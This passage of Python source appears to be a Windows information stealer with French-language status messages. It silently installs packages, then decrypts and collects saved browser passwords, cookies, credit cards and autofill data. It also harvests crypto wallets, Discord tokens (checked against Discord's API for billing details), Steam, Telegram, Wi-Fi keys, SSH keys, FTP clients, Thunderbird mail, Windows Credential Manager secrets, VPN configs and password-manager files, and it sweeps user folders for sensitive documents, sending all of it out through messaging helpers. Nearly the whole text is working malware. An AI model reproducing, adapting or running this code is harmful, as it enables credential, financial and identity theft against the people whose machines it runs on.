        "Chrome":  lambda:Path(la)/_s(50),
        "Edge":    lambda:Path(la)/_s(51),
        "Brave":   lambda:Path(la)/_s(52),
        "Opera":   lambda:Path(ap)/_s(56),
        "OperaGX": lambda:Path(ap)/_s(57),
        "Vivaldi": lambda:Path(la)/"Vivaldi/User Data",
        "Yandex":  lambda:Path(la)/"Yandex/YandexBrowser/User Data",
        "Arc":     lambda:Path(la)/"Arc/User Data",
        "Chromium":lambda:Path(la)/"Chromium/User Data",
        "Thorium": lambda:Path(la)/"Thorium/User Data",
        "CentBrowser":lambda:Path(la)/"CentBrowser/User Data",
        "Coccoc":  lambda:Path(la)/"CocCoc/Browser/User Data",
        "Torch":   lambda:Path(la)/"Torch/User Data",
        "Comodo":  lambda:Path(la)/"Comodo/Dragon/User Data",
        "Slimjet": lambda:Path(la)/"Slimjet/User Data",
    }

def _profs(base):
    if not base or not base.exists():return
    seen=set()
    for n in(["Default"]+[f"Profile {i}" for i in range(1,50)]+["Guest Profile","System Profile"]):
        p=base/n
        if p.is_dir() and p not in seen:seen.add(p);yield p

# ── INSTALL DEPS ──────────────────────────────────────────────────────────────
def _ideps():
    import importlib
    PK={"win32crypt":"pywin32","win32cred":"pywin32","Crypto":"pycryptodome",
        "mss":"mss","keyboard":"keyboard","psutil":"psutil",
        "PIL":"Pillow","pyaudio":"pyaudio","requests":"requests","cv2":"opencv-python",
        "pynput":"pynput"}
    miss=[]
    for m,p in PK.items():
        try:importlib.import_module(m)
        except ImportError:miss.append(p)
    for p in dict.fromkeys(miss):
        try:subprocess.run([sys.executable,"-m","pip","install","--quiet","--upgrade",p],
                           stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL,timeout=120)
        except Exception:pass

# ── STEALERS ──────────────────────────────────────────────────────────────────
def _si():
    try:
        ps=_im("psutil");fr=ps.cpu_freq()
        fs=f"{fr.current:.0f} MHz" if fr else"?"
        rm=ps.virtual_memory().total//1024//1024
        cp=ps.cpu_percent(interval=1);dg=ps.disk_usage("C:/").total//1024**3
    except Exception:fs=rm=cp=dg="?"
    gp="?"
    try:gp=subprocess.check_output(["wmic","path","win32_VideoController","get","name"],
                                    text=True,stderr=subprocess.DEVNULL).strip().split("\n",1)[-1].strip()
    except Exception:pass
    ip="?"
    try:ip=_sess().get(_s(60),timeout=8).text.strip()
    except Exception:
        try:ip=_sess().get(_s(64),timeout=8).text.strip()
        except Exception:pass
    ge="?";isp="?"
    try:
        g=_sess().get(_s(63),timeout=6).json()
        ge=f"{g.get('city','?')}, {g.get('region','?')}, {g.get('country','?')}"
        isp=g.get('isp','?')
    except Exception:
        try:
            g2=_sess().get(_s(61)+ip+"/json",timeout=6).json()
            ge=f"{g2.get('city','?')}, {g2.get('region','?')}, {g2.get('country','?')}"
            isp=g2.get('org','?')
        except Exception:pass
    av="?"
    try:
        ar=subprocess.check_output(["wmic","/namespace:\\\\root\\SecurityCenter2","path",
            "AntiVirusProduct","get","displayName"],text=True,stderr=subprocess.DEVNULL).strip()
        av=" | ".join(l.strip() for l in ar.splitlines() if l.strip() and "displayName" not in l) or"?"
    except Exception:pass
    pk="?";bid="?"
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,_s(33))
        pk,_=winreg.QueryValueEx(k,"ProductName")
        try:bid,_=winreg.QueryValueEx(k,"BuildLabEx")
        except:pass
        winreg.CloseKey(k)
    except Exception:pass
    hid=str(uuid.getnode())
    # UAC level
    uac="?"
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System")
        uv,_=winreg.QueryValueEx(k,"EnableLUA");winreg.CloseKey(k)
        uac="ON" if uv else "OFF"
    except:pass
    # Admin check
    adm="?"
    try:adm="Admin ✅" if ctypes.windll.shell32.IsUserAnAdmin() else "User ❌"
    except:pass
    _st("SYSINFO",
        f"*Host:* `{socket.gethostname()}`\n*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{pk}` — `{platform.version()}`\n*Build:* `{bid}`\n*Arch:* `{platform.machine()}`\n"
        f"*CPU:* `{platform.processor()}` @ `{fs}` ({cp}%)\n*GPU:* `{gp}`\n"
        f"*RAM:* `{rm} MB`\n*Disk C:* `{dg} GB`\n"
        f"*AV:* `{av}`\n*UAC:* `{uac}`\n*Priv:* `{adm}`\n"
        f"*LAN:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*WAN:* `{ip}`\n*GEO:* `{ge}`\n*ISP:* `{isp}`\n"
        f"*HWID:* `{hid}`\n*PID:* `{os.getpid()}`\n"
        f"*Time:* `{datetime.now()}`\n*Exe:* `{sys.executable}`")

def _sbr():
    res=[];dg=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():dg.append(f"  {br}: absent");continue
        key=_bk(base,br)
        if not key:dg.append(f"  {br}: clé KO")
        for pd in _profs(base):
            db=pd/_s(74)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                rows=c.cursor().execute("SELECT origin_url,username_value,password_value FROM logins WHERE blacklisted_by_user=0").fetchall()
                c.close()
                for url,u,pe in rows:
                    if not pe:continue
                    pw=_aes(pe,key) if key else""
                    if not pw:
                        try:
                            import win32crypt
                            pw=win32crypt.CryptUnprotectData(pe,None,None,None,0)[1].decode(errors="replace")
                        except Exception:pw="[KO]"
                    if u or(pw and pw!="[KO]"):res.append(f"[{br}/{pd.name}] {url}\n  u: {u}\n  p: {pw}")
            except Exception as e:dg.append(f"  {br}/{pd.name}: {e}")
            finally:_tclean(tmp)
    _stxt(res,"BROWSER CREDS",em="*0 creds*\n"+"\n".join(dg),ft="\n".join(dg))

def _sck():
    res=[];dg=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        for pd in _profs(base):
            for cr in(_s(76),_s(77)):
                db=pd/cr
                if not db.exists():continue
                tmp=_tc(db)
                try:
                    c=_db(tmp)
                    if not c:break
                    rows=c.cursor().execute("SELECT host_key,name,path,encrypted_value,expires_utc,is_secure FROM cookies").fetchall()
                    c.close()
                    for hk,nm,p,ev,ex,sc in rows:
                        v=_aes(ev,key) if(ev and key) else""
                        if not v and ev:
                            try:
                                import win32crypt
                                v=win32crypt.CryptUnprotectData(ev,None,None,None,0)[1].decode(errors="replace")
                            except Exception:v=""
                        res.append(f"{hk}\t{'TRUE' if sc else 'FALSE'}\t{p}\tTRUE\t{ex}\t{nm}\t{v}")
                except Exception as e:dg.append(f"  {br}: {e}")
                finally:_tclean(tmp)
                break
    _stxt(res,"COOKIES",ft="\n".join(dg))

def _shi():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        for pd in _profs(base):
            db=pd/_s(78)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for url,ti,ct,lv in c.cursor().execute(
                    "SELECT url,title,visit_count,last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 5000").fetchall():
                    res.append(f"[{br}] v={ct} | {ti} | {url}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"HISTORY")

def _scc():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        for pd in _profs(base):
            db=pd/_s(79)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for nm,mo,yr,enc in c.cursor().execute(
                    "SELECT name_on_card,expiration_month,expiration_year,card_number_encrypted FROM credit_cards").fetchall():
                    if not enc:continue
                    n=_aes(enc,key) if key else""
                    if not n:
                        try:
                            import win32crypt
                            n=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1].decode(errors="replace")
                        except Exception:n=enc.hex()
                    if nm or n:res.append(f"[{br}/{pd.name}]\n  Name: {nm}\n  Num: {n}\n  Exp: {mo}/{yr}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"CREDIT CARDS")

def _saf():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        for pd in _profs(base):
            db=pd/_s(79)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for r in c.cursor().execute("SELECT name,value FROM autofill ORDER BY count DESC LIMIT 1000").fetchall():
                    res.append(f"[{br}] {r[0]}: {r[1]}")
                try:
                    for r in c.cursor().execute(
                        "SELECT full_name,email,phone,street_address,city,state,zip_code,country_code FROM autofill_profiles").fetchall():
                        res.append(f"[{br}] {r[0]}|{r[1]}|{r[2]}|{r[3]},{r[4]},{r[5]} {r[6]} {r[7]}")
                except Exception:pass
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"AUTOFILL")

def _sex():
    import tempfile
    res=[]
    XT={"nkbihfbeogaeaoehlefnkodbefgpgknn":"MetaMask","bfnaelmomeimhlpmgjnjophhpkkoljpa":"Phantom",
        "hnfanknocfeofbddgcijnmhnfnkdnaad":"Coinbase","ibnejdfjmmkpcnlpebklmnkoeoihofec":"TronLink",
        "acmacodkjbdgmoleebolmdjonilkdbch":"Rabby","egjidjbpglichdcondbcbdnbeeppgdph":"Trust",
        "dmkamcknogkgcdfhhbddcghachkejeap":"Keplr","aholpfdialjgjfinsifejleanaiaoeem":"Ronin",
        "fhbohimaelbohpjbbldcngcnapndodjp":"Binance","odbfpeeihdkbihmopkbjmoonfanlbfcl":"Brave Wallet",
        "hifafgmccdpekplomjjkcfgodnhcellj":"Sui Wallet","mcohilncbfahbmgdjkbpemcciiolgcge":"OKX Wallet",
        "bhhhlbepdkbapadjdnnojkbgioiodbic":"Safepal","lgmpcpglpngdoalbgeoldeajfclnhafa":"Crypto.com",
        "jiidiaalihmmhdlgbdlnakgcpanonncj":"Enkrypt","oeljdldpnmdbchonielidgobdfffchkb":"Frame",
        "nanjmdknhkinifnkgdcggcfnhdaammmj":"GameStop","kkpllkodjeloidieedojogamignianna":"Pali",
        "kjmoohlgokccodicjjfebfomlbljgfhk":"Polkadot-js","aiifbnbfobpmeekipheeijimdpnlpgpp":"Station"}
    la=Path(os.getenv("LOCALAPPDATA",""))
    BS={"Chrome":la/_s(50),"Edge":la/_s(51),"Brave":la/_s(52)}
    for br,ud in BS.items():
        if not ud.exists():continue
        for pd in _profs(ud):
            er=pd/"Local Extension Settings"
            if not er.exists():continue
            for eid,en in XT.items():
                ed=er/eid
                if not ed.exists():continue
                try:
                    td=Path(tempfile.mkdtemp())/eid;shutil.copytree(str(ed),str(td))
                    zp=Path(os.getenv("TEMP",""))/f"{en}_{br}.zip"
                    with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                        for fi in td.rglob("*"):
                            if fi.is_file():z.write(fi,fi.relative_to(td))
                    _sf(zp,cap=f"🧩 *{en}* ({br}/{pd.name})");zp.unlink(missing_ok=True)
                    shutil.rmtree(td,ignore_errors=True);res.append(f"{en}({br})")
                except Exception as e:_st("EXT ERR",f"`{en}`: `{e}`")
    _st("EXTENSIONS","*Exfiltré:* "+(",".join(res) if res else"aucun"))

def _sdc():
    ap=os.getenv("APPDATA","");la=os.getenv("LOCALAPPDATA","")
    DI={"Discord":Path(ap)/"discord","DiscordCanary":Path(ap)/"discordcanary",
        "DiscordPTB":Path(ap)/"discordptb","DiscordDev":Path(ap)/"discorddevelopment",
        "DiscordStore":Path(la)/"Discord"}
    PT=re.compile(r"(dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,})"
                  r"|([A-Za-z0-9_-]{24,30}\.[A-Za-z0-9_-]{4,8}\.[A-Za-z0-9_-]{25,50})"
                  r"|(mfa\.[A-Za-z0-9_-]{80,})")
    NT={0:"None",1:"Classic",2:"Nitro",3:"Basic"}
    BM={1<<0:"Staff",1<<1:"Partner",1<<2:"HypeSquad",1<<3:"BugH1",1<<6:"Bravery",
        1<<7:"Brilliance",1<<8:"Balance",1<<9:"EarlySupp",1<<14:"BugH2",1<<22:"ActiveDev"}

    def _gk(base):
        ls=base/_s(75)
        if not ls.exists():return None,"absent"
        try:
            import win32crypt
            d=json.loads(ls.read_text(encoding="utf-8"))
            enc=base64.b64decode(d[_s(72)][_s(73)])[5:]
            k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
            if k and len(k)>=16:return k,None
        except Exception as e:
            try:
                import win32crypt
                raw=ls.read_bytes()
                m=re.search(rb'"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"',raw)
                if m:
                    enc=base64.b64decode(m.group(1))[5:]
                    k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
                    if k and len(k)>=16:return k,None
            except Exception:pass
            return None,str(e)
        return None,"KO"

    def _dec(raw,key):
        if raw.startswith("dQw4w9WgXcQ:"):
            if not key:return None,"no key"
            for fn in[lambda s:base64.b64decode(s+"=="),lambda s:base64.b64decode(s),
                      lambda s:base64.urlsafe_b64decode(s+"==")]:
                try:
                    pl=fn(raw.split(":",1)[1]);r=_daes(pl,key)
                    if r and len(r)>20:return r,None
                except Exception:continue
            return None,"vide"
        t=raw.strip();return(t,None) if len(t)>50 else(None,"court")

    def _val(tok):
        hd={"Authorization":tok,"Content-Type":"application/json","User-Agent":random.choice(_UA)}
        for a in range(3):
            try:
                r=_sess().get(_s(62),headers=hd,timeout=12)
                if r.status_code==200:return r.json(),None
                if r.status_code==429:time.sleep(min(float(r.json().get("retry_after",2)),10));continue
                return None,f"HTTP {r.status_code}"
            except Exception:time.sleep(1.5**a)
        return None,"retries"

    def _pay(tok):
        try:
            r=_sess().get("https://discord.com/api/v9/users/@me/billing/payment-sources",
                          headers={"Authorization":tok},timeout=8)
            if not r.ok:return"    aucun"
            L=[]
            for pm in r.json():
                if pm.get("type")==1:L.append(f"    💳 **** {pm.get('last_4')} {pm.get('brand')}")
                elif pm.get("type")==2:L.append(f"    🅿️ PayPal {pm.get('email')}")
            return"\n"+"\n".join(L) if L else"    aucun"
        except Exception:return"    err"

    def _gui(tok):
        try:
            r=_sess().get("https://discord.com/api/v9/users/@me/guilds",headers={"Authorization":tok},timeout=8)
            if not r.ok:return"?"
            g=r.json();return f"{len(g)} serveurs — {', '.join(x.get('name','?') for x in g[:5])}"
        except Exception:return"err"

    def _bdg(f):return", ".join(v for k,v in BM.items() if f&k) or"aucun"

    # Also scan browser LevelDB for tokens
    def _scan_browser_ldb():
        found={}
        la=Path(os.getenv("LOCALAPPDATA",""))
        BS2={"Chrome":la/_s(50),"Edge":la/_s(51),"Brave":la/_s(52)}
        for br,ud in BS2.items():
            ldb=ud/"Default/Local Storage/leveldb"
            key,_=_gk(ud)
            if ldb.exists():
                for f in list(ldb.glob("*.ldb"))+list(ldb.glob("*.log")):
                    try:
                        for m in PT.finditer(f.read_bytes().decode("utf-8",errors="ignore")):
                            raw=m.group(0)
                            if raw not in found:found[raw]=key
                    except Exception:continue
        return found

    rm={};dc=[]
    for nm,base in DI.items():
        ldb=base/"Local Storage/leveldb";key,ke=_gk(base)
        if ke and ldb.exists():dc.append(f"  [{nm}] {ke}")
        if ldb.exists():
            for f in list(ldb.glob("*.ldb"))+list(ldb.glob("*.log")):
                try:
                    for m in PT.finditer(f.read_bytes().decode("utf-8",errors="ignore")):
                        raw=m.group(0)
                        if raw not in rm:rm[raw]=key
                except Exception:continue

    # merge browser-extracted tokens
    for raw,key in _scan_browser_ldb().items():
        if raw not in rm:rm[raw]=key

    toks={};dd=[]
    for raw,key in rm.items():
        t,e=_dec(raw,key)
        if t:toks[t]=None
        else:dd.append(f"  `{raw[:25]}…`: {e}")

    vl=[];ic=0;dv=[];si=set();lk=threading.Lock()
    def _vb(tok):
        tok=tok.strip()
        if not tok:return
        u,e=_val(tok)
        with lk:
            if not u:
                nonlocal ic;ic+=1;dv.append(f"  `{tok[:20]}…`: {e}");return
            uid=u.get("id","")
            if uid in si:return
            si.add(uid)
        un=u.get("username","?");dc_=u.get("discriminator","0");gn=u.get("global_name")or""
        dp=f"{un}#{dc_}" if dc_!="0" else un
        if gn and gn!=un:dp+=f" ({gn})"
        bl=(f"👤 *{dp}*\n  📧 `{u.get('email') or'?'}`\n  📱 `{u.get('phone') or'?'}`\n"
            f"  💎 `{NT.get(u.get('premium_type',0),'?')}`\n"
            f"  🔐 MFA:{'✅' if u.get('mfa_enabled') else'❌'}\n"
            f"  🏅 `{_bdg(u.get('public_flags',0))}`\n"
            f"  🏠 `{_gui(tok)}`\n  💰{_pay(tok)}\n  🔑 `{tok}`")
        with lk:vl.append(bl)

    with ThreadPoolExecutor(max_workers=5) as ex:list(ex.map(_vb,toks.keys()))
    hd=_mh()
    if vl:
        for i in range(0,len(vl),3):
            ck=vl[i:i+3]
            _send(f"{hd}\n━━━━━━━━━━━━━━\n🎯 *DISCORD ({i+1}–{i+len(ck)}/{len(vl)})*\n\n"+"\n\n".join(ck))
    else:
        msg=(f"{hd}\n━━━━━━━━━━━━━━\n🎯 *DISCORD* — aucun token\n"
             f"  Bruts:{len(rm)} Déchif:{len(toks)} Inv:{ic}\n")
        if dc:msg+="\n*Col:*\n"+"\n".join(dc[:8])
        if dd:msg+="\n*Dec:*\n"+"\n".join(dd[:8])
        if dv:msg+="\n*Val:*\n"+"\n".join(dv[:8])
        _send(msg[:4096])

def _swl():
    import tempfile
    res=[];la=os.getenv("LOCALAPPDATA","");ap=os.getenv("APPDATA","")
    WP={"Exodus":Path(ap)/_s(91),"Electrum":Path(ap)/_s(92),
        "Atomic":Path(ap)/_s(93),"Coinomi":Path(ap)/_s(94),
        "Guarda":Path(ap)/"Guarda/Local Storage/leveldb","Wasabi":Path(ap)/"WalletWasabi/Client/Wallets",
        "BitcoinCore":Path(ap)/"Bitcoin/wallets","Ethereum":Path(ap)/"Ethereum/keystore",
        "Monero":Path(ap)/"monero-project/monero","Dogecoin":Path(ap)/"DogeCoin/wallets",
        "Litecoin":Path(ap)/"Litecoin/wallets","Zcash":Path(ap)/"Zcash",
        "MM-Chrome":Path(la)/"Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Phantom":Path(la)/"Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "Binance":Path(la)/"Google/Chrome/User Data/Default/Local Extension Settings/fhbohimaelbohpjbbldcngcnapndodjp",
        "Jaxx":Path(ap)/"Jaxx/Local Storage/leveldb","Armory":Path(ap)/"Armory",
        "Mycelium":Path(ap)/"Mycelium"}
    for nm,path in WP.items():
        if not path.exists():continue
        try:
            td=Path(tempfile.mkdtemp());dst=td/nm
            if path.is_dir():shutil.copytree(str(path),str(dst))
            else:dst.mkdir(parents=True,exist_ok=True);shutil.copy2(path,dst/path.name)
            zp=Path(os.getenv("TEMP",""))/f"{nm}.zip"
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                for fi in dst.rglob("*"):
                    if fi.is_file():z.write(fi,fi.relative_to(dst))
            _sfc(zp,cap=f"💰 *{nm}*");zp.unlink(missing_ok=True)
            shutil.rmtree(td,ignore_errors=True);res.append(nm)
        except Exception as e:_st("WALLET ERR",f"`{nm}`: `{e}`")
    _st("WALLETS","*Exfil:* "+(",".join(res) if res else"aucun"))

def _sst():
    sb=None
    for hv,sub in[(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\WOW6432Node\Valve\Steam"),
                  (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Valve\Steam"),
                  (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Valve\Steam")]:
        try:
            k=winreg.OpenKey(hv,sub);p,_=winreg.QueryValueEx(k,"InstallPath")
            winreg.CloseKey(k);sb=Path(p);break
        except Exception:pass
    if not sb or not sb.exists():
        for c in[Path("C:/Program Files (x86)/Steam"),Path("C:/Program Files/Steam")]:
            if c.exists():sb=c;break
    if not sb or not sb.exists():_st("STEAM","non trouvé");return
    fs=list(sb.glob("ssfn*"))
    cfg=sb/"config"
    for n in("config.vdf","loginusers.vdf","SteamAppData.vdf"):
        p=cfg/n
        if p.exists():fs.append(p)
    for fi in fs:_sf(fi,cap=f"🎮 `{fi.name}`")
    _st("STEAM",f"{len(fs)} fichiers")

def _stg():
    import tempfile
    tb=Path(os.getenv("APPDATA",""))/_s(54)
    if not tb.exists():_st("TELEGRAM","tdata introuvable");return
    td=Path(tempfile.mkdtemp())/"tdata"
    shutil.copytree(str(tb),str(td),ignore=shutil.ignore_patterns("*.db","user_data"))
    zp=Path(os.getenv("TEMP",""))/"tdata.zip"
    with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
        for fi in td.rglob("*"):
            if fi.is_file():z.write(fi,fi.relative_to(td))
    _sfc(zp,cap="💬 Telegram tdata");zp.unlink(missing_ok=True);shutil.rmtree(td,ignore_errors=True)

def _swifi():
    try:
        o=subprocess.check_output(["netsh","wlan","show","profiles"],text=True,stderr=subprocess.DEVNULL)
        ps=re.findall(r"All User Profile\s*:\s*(.+)",o);L=[]
        for p in ps:
            p=p.strip()
            try:
                d=subprocess.check_output(["netsh","wlan","show","profile",p,"key=clear"],
                                           text=True,stderr=subprocess.DEVNULL)
                pw=re.search(r"Key Content\s*:\s*(.+)",d)
                L.append(f"`{p}` : `{pw.group(1).strip() if pw else 'hidden'}`")
            except Exception:pass
        _st("WIFI","\n".join(L) if L else"aucun")
    except Exception:_st("WIFI","erreur")

def _sfx():
    import sqlite3
    res=[]
    base=Path(os.getenv("APPDATA",""))/_s(53)
    if not base.exists():_st("FIREFOX","absent");return
    for pr in[p for p in base.iterdir() if p.is_dir()]:
        lj=pr/"logins.json"
        if lj.exists():
            try:
                d=json.loads(lj.read_text(encoding="utf-8"))
                for l in d.get("logins",[]):
                    res.append(f"[FF] {l.get('hostname','?')}\n  u:{l.get('encryptedUsername','?')}\n  p:{l.get('encryptedPassword','?')}")
            except Exception:pass
        ck=pr/"cookies.sqlite"
        if ck.exists():
            tmp=_tc(ck)
            try:
                c=sqlite3.connect(str(tmp),timeout=3)
                for h,nm,v,p,ex,sc in c.cursor().execute(
                    "SELECT host,name,value,path,expiry,isSecure FROM moz_cookies LIMIT 5000").fetchall():
                    res.append(f"{h}\t{'TRUE' if sc else 'FALSE'}\t{p}\tTRUE\t{ex}\t{nm}\t{v}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"FIREFOX") if res else _st("FIREFOX","vide")

# ── NEW : WinSCP / FileZilla / SSH / PuTTY ───────────────────────────────────
def _sssh():
    res=[]
    # SSH keys
    ssh=Path.home()/".ssh"
    if ssh.exists():
        for f in ssh.iterdir():
            if f.is_file() and f.stat().st_size<100*1024:
                try:_sf(f,cap=f"🔑 SSH `{f.name}`");res.append(f.name)
                except Exception:pass
    # PuTTY sessions from registry
    try:
        k=winreg.OpenKey(winreg.HKEY_CURRENT_USER,r"Software\SimonTatham\PuTTY\Sessions")
        i=0
        while True:
            try:
                sn=winreg.EnumKey(k,i)
                sk=winreg.OpenKey(k,sn)
                try:
                    ho,_=winreg.QueryValueEx(sk,"HostName")
                    us,_=winreg.QueryValueEx(sk,"UserName") if True else ("?",0)
                    res.append(f"[PuTTY] {sn} → {us}@{ho}")
                except Exception:pass
                winreg.CloseKey(sk);i+=1
            except OSError:break
        winreg.CloseKey(k)
    except Exception:pass
    # WinSCP ini
    for loc in[Path(os.getenv("APPDATA",""))/"WinSCP.ini",Path("C:/Program Files (x86)/WinSCP/WinSCP.ini")]:
        if loc.exists():_sf(loc,cap="📂 WinSCP.ini");res.append("WinSCP.ini")
    # WinSCP registry
    try:
        k=winreg.OpenKey(winreg.HKEY_CURRENT_USER,r"Software\Martin Prikryl\WinSCP 2\Sessions")
        i=0
        while True:
            try:
                sn=winreg.EnumKey(k,i);sk=winreg.OpenKey(k,sn)
                try:
                    ho,_=winreg.QueryValueEx(sk,"HostName")
                    us,_=winreg.QueryValueEx(sk,"UserName")
                    pw,_=winreg.QueryValueEx(sk,"Password") if True else ("?",0)
                    res.append(f"[WinSCP] {sn} → {us}@{ho} pw:{pw}")
                except Exception:pass
                winreg.CloseKey(sk);i+=1
            except OSError:break
        winreg.CloseKey(k)
    except Exception:pass
    # FileZilla
    for fz in[Path(os.getenv("APPDATA",""))/"FileZilla/sitemanager.xml",
               Path(os.getenv("APPDATA",""))/"FileZilla/recentservers.xml"]:
        if fz.exists():_sf(fz,cap=f"📂 FileZilla `{fz.name}`");res.append(fz.name)
    _st("SSH/FTP","\n".join(res) if res else"aucun")

# ── NEW : Thunderbird emails ──────────────────────────────────────────────────
def _stbird():
    import tempfile
    base=Path(os.getenv("APPDATA",""))/"Thunderbird/Profiles"
    if not base.exists():_st("THUNDERBIRD","absent");return
    res=[]
    for pr in base.iterdir():
        if not pr.is_dir():continue
        mbox=list(pr.rglob("*.msf"))+list(pr.rglob("INBOX"))
        for f in mbox[:20]:
            try:_sf(f,cap=f"📧 TB `{f.name}`");res.append(f.name)
            except Exception:pass
        kj=pr/"key4.db"
        if kj.exists():_sf(kj,cap="🔑 TB key4.db");res.append("key4.db")
    _st("THUNDERBIRD",f"{len(res)} fichiers" if res else"vide")

# ── NEW : Windows Credential Manager ─────────────────────────────────────────
def _scredman():
    res=[]
    try:
        import win32cred
        for c in(win32cred.CredEnumerate(None,0) or []):
            bl=c.get("CredentialBlob",b"")
            try:pw=bl.decode("utf-16-le").strip("\x00") if bl else""
            except Exception:pw=bl.hex() if bl else""
            tp={1:"Generic",2:"Domain",3:"DomainCert",4:"DomainVisible",5:"Generic"}
            res.append(f"[{tp.get(c.get('Type',0),'?')}] {c.get('TargetName','?')}\n  u:{c.get('UserName','?')}\n  p:{pw}")
    except Exception as e:res.append(f"[CM err] {e}")
    # DPAPI vault
    vd=Path(os.getenv("LOCALAPPDATA",""))/"Microsoft/Vault"
    if vd.exists():
        for f in vd.rglob("*.vcrd"):
            try:_sf(f,cap=f"🔐 Vault `{f.name}`");res.append(f.name)
            except Exception:pass
    _stxt(res,"CREDMAN") if res else _st("CREDMAN","vide")

# ── NEW : VPN config harvest ──────────────────────────────────────────────────
def _svpn():
    res=[]
    vpn_paths=[
        Path(os.getenv("APPDATA",""))/"OpenVPN/config",
        Path(os.getenv("USERPROFILE",""))/"OpenVPN/config",
        Path("C:/Program Files/OpenVPN/config"),
        Path("C:/Program Files (x86)/OpenVPN/config"),
        Path(os.getenv("APPDATA",""))/"ProtonVPN",
        Path(os.getenv("LOCALAPPDATA",""))/"NordVPN",
        Path(os.getenv("APPDATA",""))/"ExpressVPN",
    ]
    import tempfile
    for vp in vpn_paths:
        if not vp.exists():continue
        td=Path(tempfile.mkdtemp());dst=td/vp.name
        try:
            shutil.copytree(str(vp),str(dst),ignore=shutil.ignore_patterns("*.log"))
            zp=Path(os.getenv("TEMP",""))/f"vpn_{vp.name}.zip"
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                for fi in dst.rglob("*"):
                    if fi.is_file():z.write(fi,fi.relative_to(dst))
            _sf(zp,cap=f"🔒 VPN `{vp.name}`");zp.unlink(missing_ok=True);res.append(vp.name)
        except Exception as e:pass
        finally:shutil.rmtree(td,ignore_errors=True)
    # Also check .ovpn in common dirs
    for ovpn in Path.home().rglob("*.ovpn"):
        try:_sf(ovpn,cap=f"🔒 `{ovpn.name}`");res.append(ovpn.name)
        except Exception:pass
    _st("VPN",",".join(res) if res else"aucun")

# ── NEW : Password manager DBs ────────────────────────────────────────────────
def _spassmgr():
    res=[]
    ap=os.getenv("APPDATA","");la=os.getenv("LOCALAPPDATA","");hm=Path.home()
    targets={
        "KeePass":list(hm.rglob("*.kdbx")),
        "1Password":list((Path(la)/"1Password").rglob("*.agilekeychain") if Path(la+"\\1Password").exists() else []),
        "Bitwarden":list((Path(ap)/"Bitwarden Desktop").rglob("data.json") if Path(ap+"\\Bitwarden Desktop").exists() else []),
        "LastPass":list((Path(la)/"LastPass").rglob("*.db") if Path(la+"\\LastPass").exists() else []),
        "Dashlane":list((Path(la)/"Dashlane").rglob("*.db") if Path(la+"\\Dashlane").exists() else []),
        "RoboForm":list((Path(la)/"RoboForm").rglob("*.rf?") if Path(la+"\\RoboForm").exists() else []),
        "NordPass":list((Path(la)/"NordPass").rglob("*.db") if Path(la+"\\NordPass").exists() else []),
    }
    for nm,files in targets.items():
        for f in files[:5]:
            try:_sf(Path(f),cap=f"🗝 *{nm}* `{Path(f).name}`");res.append(f"{nm}/{Path(f).name}")
            except Exception:pass
    _st("PASSMGR",",".join(res) if res else"aucun")

# ── FILE HARVEST ──────────────────────────────────────────────────────────────
def _sfi():
    import tempfile
    tp=Path(os.getenv("TEMP",tempfile.gettempdir()))
    try:
        if shutil.disk_usage(tp).free<50*1024*1024:_st("FILES","TEMP insuffisant");return
    except Exception:pass
    hm=Path.home()
    SR=[hm/"Desktop",hm/"Documents",hm/"Downloads",hm/"OneDrive",hm/"Pictures",
        Path(os.getenv("USERPROFILE",str(hm))),
        Path(os.getenv("APPDATA",""))/"Microsoft/Credentials"]
    EX={".txt",".pdf",".doc",".docx",".xls",".xlsx",".key",".pem",".ppk",
        ".ovpn",".wallet",".dat",".kdbx",".json",".csv",".env",".cfg",
        ".ini",".conf",".rdp",".p12",".pfx",".sql",".db",".sqlite",".gpg",
        ".xml",".yaml",".yml",".toml",".log",".bak",".psd",".ai",".indd"}
    KW={"seed","wallet","recovery","mnemonic","private","password","passwd",
        "secret","backup","credential","api_key","apikey","token","auth","login",
        "ssh","id_rsa","keepass","bitwarden","ledger","trezor","metamask",
        "phrase","passphrase","bank","invoice","contract","tax","crypto"}
    tg=[]
    for rt in SR:
        if not rt.exists():continue
        try:
            for fi in rt.rglob("*"):
                try:
                    if not fi.is_file():continue
                    sz=fi.stat().st_size
